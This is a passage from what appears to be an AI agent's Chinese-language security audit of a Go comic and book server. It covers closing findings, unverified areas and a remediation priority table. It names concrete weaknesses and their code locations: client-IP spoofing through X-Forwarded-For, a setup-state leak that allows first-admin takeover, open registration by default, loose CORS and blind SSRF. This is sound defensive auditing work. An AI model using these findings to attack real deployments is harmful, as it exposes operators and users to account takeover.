14. **BasePath 处理**：`NormalizeBasePath` 拒绝 `..`、`\`、`?`、`#`、协议前缀与控制字符（`config.go:632-671`），`JoinBasePath` 一致（`:694-714`），SPA 层做前缀边界校验（`spa.go:162-178`），未发现通过 basepath/双斜杠/大小写切换绕过鉴权的路径（`/api` 前缀判定同时覆盖 `JoinBasePath("/api/")` 与裸 `/api/`，`spa.go:181-182`）。
15. **辅助中间件**：`ownership_reconcile_middleware.go`、`series_scan_middleware.go` 只做 DB 维护（预览/重建），有全局互斥与 15s 节流、失败只记日志，不接受用户输入，未发现可被滥用的放大点；`LibraryTypeGuard`（`library_type.go`）只做类型白名单，解析失败时放行给下游校验（fail-open 但下游有校验，且仅管理员可达）；`ScraperRequired` 默认关闭（`config.go:476-483`）。

---

## 四、遗留不确定项

1. **反代与缓存配置未知**：P2-1/P2-2 的实际危害取决于部署层（Nginx `proxy_cache`、Cloudflare、`client_max_body_size`、容器日志轮转）。建议在生产 compose/Nginx 模板中显式给出 `client_max_body_size`、`proxy_cache_bypass $cookie_nowen_session`、日志 `max-size` 的安全示例。
2. **前端 `sw.js` 缓存策略未审计**（属另一 agent 范围）：需确认 Service Worker 是否会把带 Cookie 的 `/api/*` 响应写入 CacheStore 并跨会话复用。
3. **`isHTML` 判定条件未完全追踪**：`TextReaderView.tsx:1651` 的 HTML 分支由服务端 `mimeType` 决定，我只确认了服务端会在 HTML 章节返回 `text/html`，未逐条验证所有格式（TXT/EPUB/MOBI/AZW3）的 mimeType 赋值路径，故 P3-2 的实际可达面可能有±。
4. **`checkComicAccess` 的 fail-open 分支**：我确认当前所有调用点都在鉴权之后（不可达），但未穷举"未来路由"；建议直接改为 fail-closed 以消除隐患。
5. **未运行验证**：按要求未启动服务、未发请求。gin `ClientIP()` 的行为结论基于 `go.mod` 声明的 v1.10.0 与本地 module cache 中同版本源码；若实际构建使用了替换/升级的 gin 版本（`go.mod` 无 `replace`），P1-1 需按新版本 `defaultTrustedCIDRs` 复核。
6. **Flutter/OPDS 客户端侧**：未审计客户端是否会把凭据放入 URL、是否在 HTTP 下发送 Cookie（`auth.go:283-292` 的注释提到 dio_cookie_manager 依赖非 Secure Cookie），可能影响 P3-4 中会话 Cookie 结论的实际风险等级。

---

## 五、修复优先级建议

| 优先级 | 项 | 一句话动作 |
|:--|:--|:--|
| 立即 | P1-1 | `SetTrustedProxies(回环/反代网段)`，并在反代层强制覆盖 XFF |
| 立即 | P1-2 | `/api/auth/me` 不泄露 `needsSetup`；首次管理员创建改为一次性 setup token |
| 立即 | P1-4 | `registrationMode` 默认改 `closed`（或首启后强制显式开启） |
| 立即 | P1-3 | `PUT /api/jm/settings` 的 `proxy`/`downloadDir` 收进 `AdminRequired` |
| 短期 | P2-1 | 受保护媒体统一 `Cache-Control: private` + `Vary: Cookie` |
| 短期 | P2-2 | 全局 `http.MaxBytesReader`（JSON 1–2MB） |
| 短期 | P2-3 | CORS 改精确 origin 白名单，仅非 release 模式启用 |
| 短期 | P2-4 | `/api/site-settings` 未鉴权响应裁剪掉所有绝对路径 |
| 计划 | P3-* | panic 文案收敛、日志脱敏与轮转、`.html` 章节净化、诊断接口收紧、Cookie `Secure`、盲 SSRF 过滤 |
